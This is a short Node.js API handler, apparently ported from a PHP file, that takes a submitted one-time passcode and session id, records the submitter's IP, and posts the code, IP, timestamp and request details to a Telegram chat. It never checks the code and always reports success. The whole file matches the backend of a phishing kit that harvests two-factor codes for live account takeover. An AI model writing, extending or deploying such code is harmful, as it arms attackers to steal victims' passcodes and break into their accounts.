'use strict';

/**
 * POST /server/api/otp.php  —  was server/api/otp.php
 * Body (form-urlencoded): session_id, code
 */
const { field, invalid, ok, serverError } = require('../../lib/http');
const { getIPAddress } = require('../../lib/request');
const { now } = require('../../lib/format');
const messages = require('../../lib/messages');
const { telegramMessage } = require('../../lib/telegram');
const sessions = require('../../lib/session-store');

module.exports = async function otp(req, res) {
  try {
    const value = field(req, 'code');
    const sessionId = field(req, 'session_id');

    if (!value || !sessionId) return invalid(res);

    const ip = getIPAddress(req);
    const date = now();

    sessions.addEvent(sessionId, { type: 'otp', ip });

    await telegramMessage(messages.otp({ sessionId, otp: value, ip, date, req }));

    return ok(res, { status: 'success' });
  } catch (err) {
    console.error('[otp]', err);
    return serverError(res);
  }
};
